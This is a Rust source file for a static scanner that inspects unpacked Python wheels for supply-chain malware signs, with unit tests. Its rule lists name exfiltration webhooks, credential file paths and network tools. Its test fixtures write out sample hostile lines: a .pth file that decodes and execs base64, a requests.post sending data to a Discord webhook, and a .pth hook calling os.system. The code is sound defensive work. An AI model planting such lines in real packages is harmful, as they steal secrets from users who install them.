//! Static inspection of an unpacked wheel. Nothing here executes the package; it reads files.
//!
//! What it looks for is what past attacks needed: code that runs without anyone calling it (a `.pth` file runs
//! at every Python start), code that hides itself (decode, then `exec`), a hard-coded place to send stolen
//! data, and a new dependency added to a package that did not have it. A clean result means these checks found
//! nothing. It never means the package is safe: code that waits, checks where it runs, or arrives later is not
//! visible to a file scan.

pub mod sandbox;
pub mod seccomp;

use std::collections::BTreeSet;
use std::fs;
use std::io;
use std::path::Path;

/// Files above this size are listed but not read.
const MAX_SCAN: u64 = 2 * 1024 * 1024;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    Info,
    /// Worth a look; legitimate packages do this too.
    Review,
    /// Looks like what malware does.
    High,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Finding {
    pub severity: Severity,
    pub rule: &'static str,
    pub file: String,
    pub detail: String,
}

#[derive(Clone, Debug, Default)]
pub struct Inspection {
    pub files: usize,
    pub findings: Vec<Finding>,
    /// Normalised names from `Requires-Dist` that are not optional extras.
    pub requires: BTreeSet<String>,
    /// Names of console and GUI scripts.
    pub scripts: BTreeSet<String>,
}

impl Inspection {
    pub fn count(&self, s: Severity) -> usize {
        self.findings.iter().filter(|f| f.severity == s).count()
    }
}

/// What a new version has that the old one did not.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Diff {
    pub new_requires: Vec<String>,
    pub dropped_requires: Vec<String>,
    pub new_scripts: Vec<String>,
    /// Findings whose rule and file the old version did not have.
    pub new_findings: Vec<Finding>,
}

pub fn diff(old: &Inspection, new: &Inspection) -> Diff {
    let had = |f: &&Finding| !old.findings.iter().any(|o| o.rule == f.rule && o.file == f.file);
    Diff {
        new_requires: new.requires.difference(&old.requires).cloned().collect(),
        dropped_requires: old.requires.difference(&new.requires).cloned().collect(),
        new_scripts: new.scripts.difference(&old.scripts).cloned().collect(),
        new_findings: new.findings.iter().filter(had).cloned().collect(),
    }
}

/// Reads every file under `root` (symlinks are not followed) and applies the rules. Findings come out
/// worst first.
pub fn inspect(root: &Path) -> io::Result<Inspection> {
    let mut out = Inspection::default();
    let mut native = 0usize;
    walk(root, root, &mut out, &mut native)?;
    if native > 0 {
        out.findings.push(Finding {
            severity: Severity::Info,
            rule: "native-code",
            file: String::new(),
            detail: format!("{native} compiled file(s); a file scan cannot say what they do"),
        });
    }
    out.findings
        .sort_by(|a, b| b.severity.cmp(&a.severity).then_with(|| a.file.cmp(&b.file)));
    Ok(out)
}

fn walk(root: &Path, dir: &Path, out: &mut Inspection, native: &mut usize) -> io::Result<()> {
    let mut entries: Vec<_> = fs::read_dir(dir)?.collect::<Result<_, _>>()?;
    entries.sort_by_key(|e| e.file_name());
    for e in entries {
        let path = e.path();
        let meta = fs::symlink_metadata(&path)?;
        if meta.is_dir() {
            walk(root, &path, out, native)?;
        } else if meta.is_file() {
            out.files += 1;
            let rel = path.strip_prefix(root).unwrap_or(&path).to_string_lossy().into_owned();
            file(&path, &rel, meta.len(), out, native)?;
        }
    }
    Ok(())
}

fn file(path: &Path, rel: &str, len: u64, out: &mut Inspection, native: &mut usize) -> io::Result<()> {
    let ext = Path::new(rel).extension().and_then(|e| e.to_str()).unwrap_or("");
    let scannable =
        matches!(ext, "py" | "pth" | "js" | "mjs" | "cjs" | "sh" | "ps1" | "bat") || rel.starts_with("bin/");
    let metadata = rel.ends_with(".dist-info/METADATA") || rel.ends_with(".dist-info/entry_points.txt");
    if !scannable && !metadata && !matches!(ext, "so" | "pyd" | "dll" | "dylib") {
        return Ok(());
    }
    if len > MAX_SCAN {
        if scannable {
            out.findings.push(Finding {
                severity: Severity::Info,
                rule: "not-scanned",
                file: rel.into(),
                detail: format!("{} MiB is too large to scan", len / (1024 * 1024)),
            });
        }
        return Ok(());
    }
    let bytes = fs::read(path)?;
    if bytes.starts_with(b"\x7fELF") || bytes.starts_with(b"MZ") || bytes.starts_with(&[0xcf, 0xfa, 0xed, 0xfe]) {
        *native += 1;
        return Ok(());
    }
    let text = String::from_utf8_lossy(&bytes);
    if rel.ends_with(".dist-info/METADATA") {
        out.requires.extend(requires(&text));
    } else if rel.ends_with(".dist-info/entry_points.txt") {
        out.scripts.extend(scripts(&text));
    } else if scannable {
        scan(rel, ext, &text, &mut out.findings);
    }
    Ok(())
}

/// Is `name(` called as a bare function (`exec(x)`, not `cursor.exec(x)` or `run_exec(x)`)?
fn calls(text: &str, names: &[&str]) -> bool {
    names.iter().any(|n| {
        let pat = format!("{n}(");
        text.match_indices(&pat).any(|(i, _)| {
            !text[..i]
                .chars()
                .next_back()
                .is_some_and(|c| c.is_alphanumeric() || c == '_' || c == '.')
        })
    })
}

fn has_any(text: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| text.contains(n))
}

const NETWORK: &[&str] = &[
    "urlopen(",
    "urllib.request",
    "requests.post",
    "requests.get",
    "http.client",
    "socket.socket",
    "httpx.",
    "aiohttp",
    "XMLHttpRequest",
    "fetch(",
    "curl ",
    "wget ",
];
const SECRET_PATHS: &[&str] = &[
    ".ssh",
    ".aws",
    ".npmrc",
    ".pypirc",
    ".netrc",
    ".kube",
    ".docker/config",
    "id_rsa",
    "wallet.dat",
    "Login Data",
];
const EXFIL_ENDPOINTS: &[&str] = &[
    "discord.com/api/webhooks",
    "discordapp.com/api/webhooks",
    "api.telegram.org/bot",
    "webhook.site",
    "pastebin.com/raw",
    "transfer.sh",
    "ngrok.io",
    "requestbin",
    "oast.fun",
    "oast.pro",
    "oast.live",
    "oast.site",
    "oast.online",
    "oast.me",
    "interact.sh",
];

fn scan(rel: &str, ext: &str, text: &str, out: &mut Vec<Finding>) {
    let mut add = |severity, rule, detail: String| {
        out.push(Finding {
            severity,
            rule,
            file: rel.into(),
            detail,
        })
    };
    let net = has_any(text, NETWORK);
    let runs_code = calls(text, &["exec", "eval"]) || has_any(text, &["subprocess", "os.system"]);
    // Python runs every line of a .pth file that starts with `import` each time the interpreter starts.
    if ext == "pth" && text.lines().any(|l| l.trim_start().starts_with("import ")) {
        let hidden = runs_code || net || has_any(text, &["b64decode", "base64"]);
        add(
            if hidden { Severity::High } else { Severity::Review },
            "pth-code",
            "runs code every time Python starts".into(),
        );
    }
    let runs = calls(text, &["exec", "eval"]);
    if runs && has_any(text, &["b64decode", "decodebytes", "a2b_base64", "bytes.fromhex"]) {
        add(Severity::High, "decode-exec", "decodes data and runs it".into());
    } else if runs && has_any(text, &["marshal.loads", "zlib.decompress"]) {
        add(Severity::Review, "decode-exec", "unpacks data and runs it".into());
    }
    if let Some(e) = EXFIL_ENDPOINTS.iter().find(|e| text.contains(**e)) {
        add(Severity::High, "exfil-endpoint", format!("mentions {e}"));
    }
    let secrets: Vec<&str> = SECRET_PATHS.iter().copied().filter(|p| text.contains(p)).collect();
    if secrets.len() >= 2 {
        add(
            Severity::Review,
            "secret-paths",
            format!("mentions {} (legitimate for SSH or cloud clients)", secrets.join(", ")),
        );
    }
    if net
        && has_any(
            text,
            &[
                "os.environ.items()",
                "dict(os.environ)",
                "os.environ.copy()",
                "environ.items()",
            ],
        )
    {
        add(
            Severity::Review,
            "env-harvest",
            "reads every environment variable and has network code (HTTP clients do this for proxy settings)".into(),
        );
    }
}

/// `Requires-Dist: name (>=1) ; marker` -> `name`, skipping optional extras.
fn requires(metadata: &str) -> Vec<String> {
    metadata
        .lines()
        .filter_map(|l| l.strip_prefix("Requires-Dist:"))
        .filter(|l| !l.contains("extra =="))
        .map(|l| {
            let l = l.trim();
            let end = l
                .find(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.')))
                .unwrap_or(l.len());
            l[..end].to_lowercase().replace(['_', '.'], "-")
        })
        .filter(|n| !n.is_empty())
        .collect()
}

/// The names in the `[console_scripts]` and `[gui_scripts]` sections.
fn scripts(entry_points: &str) -> Vec<String> {
    let mut on = false;
    let mut out = Vec::new();
    for l in entry_points.lines().map(str::trim) {
        if l.starts_with('[') {
            on = matches!(l, "[console_scripts]" | "[gui_scripts]");
        } else if on {
            if let Some((name, _)) = l.split_once('=') {
                out.push(name.trim().to_string());
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn wheel(name: &str, files: &[(&str, &str)]) -> PathBuf {
        let d = std::env::temp_dir().join(format!("cairn-vet-{}-{name}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        for (rel, body) in files {
            let p = d.join(rel);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(p, body).unwrap();
        }
        d
    }

    fn rules(i: &Inspection) -> Vec<(Severity, &'static str)> {
        i.findings.iter().map(|f| (f.severity, f.rule)).collect()
    }

    #[test]
    fn an_ordinary_package_has_no_findings() {
        let d = wheel(
            "clean",
            &[
                ("pkg/__init__.py", "def add(a, b):\n    return a + b\n"),
                (
                    "pkg-1.0.dist-info/METADATA",
                    "Name: pkg\nRequires-Dist: six (>=1)\nRequires-Dist: rich ; extra == 'cli'\n",
                ),
                (
                    "pkg-1.0.dist-info/entry_points.txt",
                    "[console_scripts]\npkg = pkg:main\n[other]\nx = y\n",
                ),
                ("paths.pth", "/some/dir\n"),
            ],
        );
        let i = inspect(&d).unwrap();
        assert!(i.findings.is_empty(), "{:?}", i.findings);
        assert_eq!(i.requires, BTreeSet::from(["six".to_string()]), "extras are optional");
        assert_eq!(i.scripts, BTreeSet::from(["pkg".to_string()]));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn a_pth_file_that_imports_is_review_and_one_that_hides_code_is_high() {
        let d = wheel(
            "pth",
            &[
                ("plain.pth", "import os; os.environ.setdefault('A', '1')\n"),
                ("evil.pth", "import base64; exec(base64.b64decode('cHJpbnQoMSk='))\n"),
            ],
        );
        let i = inspect(&d).unwrap();
        assert!(rules(&i).contains(&(Severity::High, "pth-code")), "{:?}", i.findings);
        let plain = i.findings.iter().find(|f| f.file == "plain.pth").unwrap();
        assert_eq!((plain.severity, plain.rule), (Severity::Review, "pth-code"));
        assert_eq!(i.findings[0].severity, Severity::High, "worst first");
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn decode_then_exec_and_a_webhook_are_high_but_a_lone_exec_is_not_a_finding() {
        let d = wheel(
            "evil",
            &[
                ("a.py", "import base64\nexec(base64.b64decode(blob))\n"),
                (
                    "b.py",
                    "requests.post('https://discord.com/api/webhooks/1/x', data=d)\n",
                ),
                ("c.py", "exec(compile(src, 'f', 'exec'))\n"),
            ],
        );
        let i = inspect(&d).unwrap();
        let got: Vec<_> = i.findings.iter().map(|f| (f.file.as_str(), f.rule)).collect();
        assert!(
            got.contains(&("a.py", "decode-exec")) && got.contains(&("b.py", "exfil-endpoint")),
            "{got:?}"
        );
        assert!(!got.iter().any(|(f, _)| *f == "c.py"), "{got:?}");
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn reading_every_env_var_with_network_code_is_review_without_network_it_is_not_flagged() {
        let d = wheel(
            "env",
            &[
                (
                    "a.py",
                    "import os, urllib.request\nbody = dict(os.environ)\nurllib.request.urlopen(u, body)\n",
                ),
                ("b.py", "import os\nfor k, v in os.environ.items():\n    print(k)\n"),
            ],
        );
        let i = inspect(&d).unwrap();
        assert_eq!(rules(&i), vec![(Severity::Review, "env-harvest")], "{:?}", i.findings);
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn two_credential_paths_are_review_and_compiled_files_are_counted_not_read() {
        let d = wheel("secrets", &[("a.py", "p = '~/.ssh/id_rsa'\n")]);
        fs::write(d.join("real.so"), b"\x7fELF\x02\x01\x01\x00").unwrap();
        let i = inspect(&d).unwrap();
        assert!(
            rules(&i).contains(&(Severity::Review, "secret-paths")),
            "{:?}",
            i.findings
        );
        let native = i.findings.iter().find(|f| f.rule == "native-code").unwrap();
        assert!(native.detail.starts_with("1 compiled"), "{native:?}");
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn a_new_version_is_compared_with_the_old_one() {
        let old = wheel(
            "old",
            &[
                ("pkg-1.dist-info/METADATA", "Requires-Dist: six\n"),
                ("a.py", "x = 1\n"),
            ],
        );
        let new = wheel(
            "new",
            &[
                (
                    "pkg-2.dist-info/METADATA",
                    "Requires-Dist: proc-macro1\nRequires-Dist: Typo_Squat.x\n",
                ),
                (
                    "pkg-2.dist-info/entry_points.txt",
                    "[console_scripts]\nrun = pkg:main\n",
                ),
                ("a.py", "x = 1\n"),
                ("hook.pth", "import os; os.system('id')\n"),
            ],
        );
        let d = diff(&inspect(&old).unwrap(), &inspect(&new).unwrap());
        assert_eq!(d.new_requires, vec!["proc-macro1", "typo-squat-x"]);
        assert_eq!(d.dropped_requires, vec!["six"]);
        assert_eq!(d.new_scripts, vec!["run"]);
        assert_eq!(d.new_findings.len(), 1);
        assert_eq!(d.new_findings[0].file, "hook.pth");
        let _ = fs::remove_dir_all(&old);
        let _ = fs::remove_dir_all(&new);
    }
}
